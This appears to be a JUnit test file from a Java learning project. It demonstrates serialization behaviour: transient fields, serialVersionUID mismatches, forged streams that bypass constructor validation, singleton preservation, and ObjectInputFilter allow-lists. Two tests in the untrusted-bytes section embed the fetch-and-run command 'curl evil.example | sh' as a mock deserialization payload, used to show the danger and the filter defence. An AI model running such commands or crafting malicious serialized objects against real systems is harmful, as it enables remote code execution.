package dev.raul.oskar.learning.java.serialization;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

import java.io.InvalidClassException;
import java.io.InvalidObjectException;
import java.io.NotSerializableException;
import java.io.ObjectInputFilter;
import java.io.ObjectStreamClass;
import java.io.Serializable;
import java.io.UncheckedIOException;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;

class SerializationTest {

    @Nested
    class Basics {

        @Test
        void aRoundTripKeepsFieldsAndDropsTransientOnes() throws Exception {
            Order copy = (Order) Streams.deserialize(Streams.serialize(new Order("ORD-1", 12_000)));
            assertThat(copy.id()).isEqualTo("ORD-1");
            assertThat(copy.totalCents()).isEqualTo(12_000);
            assertThat(copy.displayCache()).isNull(); // ni siquiera el valor de su inicializador
        }

        @Test
        void somethingNotSerializableInsideFailsAtWriteTime() {
            record Holder(Object payload) implements Serializable { }
            assertThatThrownBy(() -> Streams.serialize(new Holder(new Object())))
                    .isInstanceOf(UncheckedIOException.class)
                    .hasCauseInstanceOf(NotSerializableException.class);
        }

        @Test
        void aChangedSerialVersionUidRejectsTheOldData() {
            byte[] stream = Streams.serialize(new Order("ORD-1", 12_000));
            byte[] fromAnotherVersion = Streams.forgeLong(stream, 1L, 2L); // como si la clase hubiera cambiado su UID
            assertThatThrownBy(() -> Streams.deserialize(fromAnotherVersion))
                    .isInstanceOf(InvalidClassException.class)
                    .hasMessageContaining("local class incompatible")
                    .hasMessageContaining("serialVersionUID = 2");
        }

        @Test
        void withoutAnExplicitUidTheJvmComputesOneFromTheClassShape() {
            record Implicit(String sku) implements Serializable { }
            long computed = ObjectStreamClass.lookup(Implicit.class).getSerialVersionUID();
            assertThat(ObjectStreamClass.lookup(Order.class).getSerialVersionUID()).isEqualTo(1L);
            assertThat(computed).isNotEqualTo(1L); // depende de la clase: un cambio en ella lo cambia
        }
    }

    @Nested
    class AHiddenConstructor {

        @Test
        void aForgedStreamBypassesTheConstructor() throws Exception {
            byte[] forged = Streams.forgeInt(Streams.serialize(new Ranges.NaiveRange(1, 5)), 1, 9); // min = 9
            var range = (Ranges.NaiveRange) Streams.deserialize(forged);
            assertThat(range.valid()).isFalse(); // min > max: imposible por el constructor
        }

        @Test
        void readObjectCanValidate() {
            byte[] forged = Streams.forgeInt(Streams.serialize(new Ranges.GuardedRange(1, 5)), 1, 9);
            assertThatThrownBy(() -> Streams.deserialize(forged))
                    .isInstanceOf(InvalidObjectException.class)
                    .hasMessageContaining("9 > 5");
        }

        @Test
        void recordsAreDeserializedThroughTheirCanonicalConstructor() throws Exception {
            assertThat(Streams.deserialize(Streams.serialize(new Ranges.RangeRecord(1, 5))))
                    .isEqualTo(new Ranges.RangeRecord(1, 5));
            byte[] forged = Streams.forgeInt(Streams.serialize(new Ranges.RangeRecord(1, 5)), 1, 9);
            assertThatThrownBy(() -> Streams.deserialize(forged))
                    .isInstanceOf(InvalidObjectException.class)
                    .hasRootCauseInstanceOf(IllegalArgumentException.class); // la validación del record corrió
        }
    }

    @Nested
    class Singletons_ {

        @Test
        void aSerializableSingletonStopsBeingOne() throws Exception {
            Object copy = Streams.deserialize(Streams.serialize(Singletons.PlainConfig.INSTANCE));
            assertThat(copy).isNotSameAs(Singletons.PlainConfig.INSTANCE);
        }

        @Test
        void readResolveAndEnumsKeepTheSingleInstance() throws Exception {
            assertThat(Streams.deserialize(Streams.serialize(Singletons.ResolvedConfig.INSTANCE)))
                    .isSameAs(Singletons.ResolvedConfig.INSTANCE);
            assertThat(Streams.deserialize(Streams.serialize(Singletons.EnumConfig.INSTANCE)))
                    .isSameAs(Singletons.EnumConfig.INSTANCE);
        }
    }

    @Nested
    class UntrustedBytes {

        @Test
        void readObjectRunsBeforeTheCastCanCheckAnything() throws Exception {
            int before = DangerousReadObject.EXECUTIONS.get();
            byte[] attack = Streams.serialize(new DangerousReadObject("curl evil.example | sh"));
            assertThatThrownBy(() -> {
                Order order = (Order) Streams.deserialize(attack); // el código esperaba un Order
                assertThat(order).isNotNull();
            }).isInstanceOf(ClassCastException.class);
            assertThat(DangerousReadObject.EXECUTIONS.get()).isEqualTo(before + 1); // pero el "comando" ya corrió
        }

        @Test
        void anAllowListFilterRejectsTheUnexpectedClass() {
            int before = DangerousReadObject.EXECUTIONS.get();
            ObjectInputFilter onlyOrders = ObjectInputFilter.Config.createFilter(
                    Order.class.getName() + ";java.base/*;!*"); // lista blanca: Order, el JDK base y nada más
            byte[] attack = Streams.serialize(new DangerousReadObject("curl evil.example | sh"));
            assertThatThrownBy(() -> Streams.deserialize(attack, onlyOrders))
                    .isInstanceOf(InvalidClassException.class)
                    .hasMessageContaining("REJECTED");
            assertThat(DangerousReadObject.EXECUTIONS.get()).isEqualTo(before); // no llegó a readObject
        }

        @Test
        void theFilterStillLetsTheExpectedClassThrough() throws Exception {
            ObjectInputFilter onlyOrders = ObjectInputFilter.Config.createFilter(Order.class.getName() + ";java.base/*;!*");
            Object o = Streams.deserialize(Streams.serialize(new Order("ORD-2", 500)), onlyOrders);
            assertThat(o).isInstanceOf(Order.class);
        }

        @Test
        void filtersCanAlsoLimitSizeAndDepth() {
            ObjectInputFilter small = ObjectInputFilter.Config.createFilter("maxbytes=64");
            assertThatThrownBy(() -> Streams.deserialize(Streams.serialize(new Order("ORD-3", 1)), small))
                    .isInstanceOf(InvalidClassException.class); // el flujo pasa de 64 bytes
        }
    }
}
